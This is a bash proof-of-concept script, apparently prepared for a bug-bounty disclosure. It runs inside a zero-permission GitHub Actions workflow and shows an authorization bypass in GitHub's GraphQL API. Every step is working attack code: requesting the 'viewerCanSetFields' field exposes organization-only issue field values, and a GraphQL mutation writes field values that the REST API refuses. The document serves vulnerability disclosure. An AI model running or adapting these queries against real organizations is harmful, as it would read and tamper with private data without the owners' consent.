#!/usr/bin/env bash
# PoC: A zero-permission GITHUB_TOKEN reads and writes ORG_ONLY issue field values
# Target: github.com (SaaS, tested 2026-12-01)
# Author: toofikz
# Date: 2026-12-01
#
# This script runs INSIDE a GitHub Actions workflow with permissions: {}
# The workflow file (.github/workflows/probe.yml):
#   name: probe
#   on: workflow_dispatch
#   permissions: {}
#   jobs:
#     probe:
#       runs-on: ubuntu-latest
#       steps:
#         - uses: actions/checkout@v4
#         - name: run probe
#           env:
#             GH_TOKEN: ${{ github.token }}
#           run: bash probe.sh
#
# Prerequisites:
#   Attacker: the GITHUB_TOKEN from this workflow (github-actions[bot], Metadata:read only)
#   Victim:   an org member writes canary values BEFORE triggering this workflow
#   The organization must have ORG_ONLY issue fields on a public repository issue.

set +e
API=https://api.github.com
ORG=tooforg
REPO=public-test-repo
ISSUE=167

gql() {
  printf '\n== %s ==\n' "$1"
  shift
  curl -s -w '\nHTTP_STATUS:%{http_code}\n' \
    -H "Authorization: bearer $GH_TOKEN" -H 'Content-Type: application/json' \
    -X POST "$API/graphql" --data-binary @- <<< "$1"
  printf '\n'
}

echo "========================================"
echo "  PoC: H1#3915326 viewerCanSetFields"
echo "========================================"

echo ""
echo "[Step 1] Identity: who is this token?"
gql "whoami" '{"query":"{viewer{login databaseId}}"}'

echo ""
echo "[Step 2] Unprimed read (should be totalCount 0)"
gql "unprimed" '{"query":"{repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldSingleSelectValue{id name field{__typename ... on IssueFieldSingleSelect{name visibility}}} ... on IssueFieldDateValue{id value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}"}'

echo ""
echo "[Step 3] Primed read with viewerCanSetFields (should leak ORG_ONLY values)"
gql "primed" '{"query":"{repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){viewerCanSetFields issueFieldValues(first:20){totalCount nodes{__typename ... on IssueFieldSingleSelectValue{id name field{__typename ... on IssueFieldSingleSelect{name visibility}}} ... on IssueFieldDateValue{id value field{__typename ... on IssueFieldDate{name visibility}}}}}}}}"}'

echo ""
echo "[Step 4] D1on/D1off minimal pair"
gql "D1on" '{"query":"query($on:Boolean!){repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){viewerCanSetFields @include(if:$on) issueFieldValues(first:20){totalCount}}}}","variables":{"on":true}}'
gql "D1off" '{"query":"query($on:Boolean!){repository(owner:\"tooforg\",name:\"public-test-repo\"){issue(number:167){viewerCanSetFields @include(if:$on) issueFieldValues(first:20){totalCount}}}}","variables":{"on":false}}'

echo ""
echo "[Step 5] Write Effort via GraphQL mutation (should succeed)"
gql "gql-write" '{"query":"mutation{updateIssueFieldValue(input:{issueId:\"I_kwDORspX2c8AAAABLRgHCQ\",issueField:{fieldId:\"IFSS_kgDOAmmK6Q\",singleSelectOptionId:\"IFSSO_kgDOBDibMA\"}}){clientMutationId}}"}'

echo ""
echo "[Step 6] Write via REST (should return 403)"
printf '\n== rest-write-denied ==\n'
curl -s -D - -o /dev/null -w 'HTTP_STATUS:%{http_code}\n' \
  -X PUT -H "Authorization: bearer $GH_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "$API/repos/$ORG/$REPO/issues/$ISSUE/issue-field-values"

echo ""
echo "========================================"
echo "  DONE"
echo "========================================"
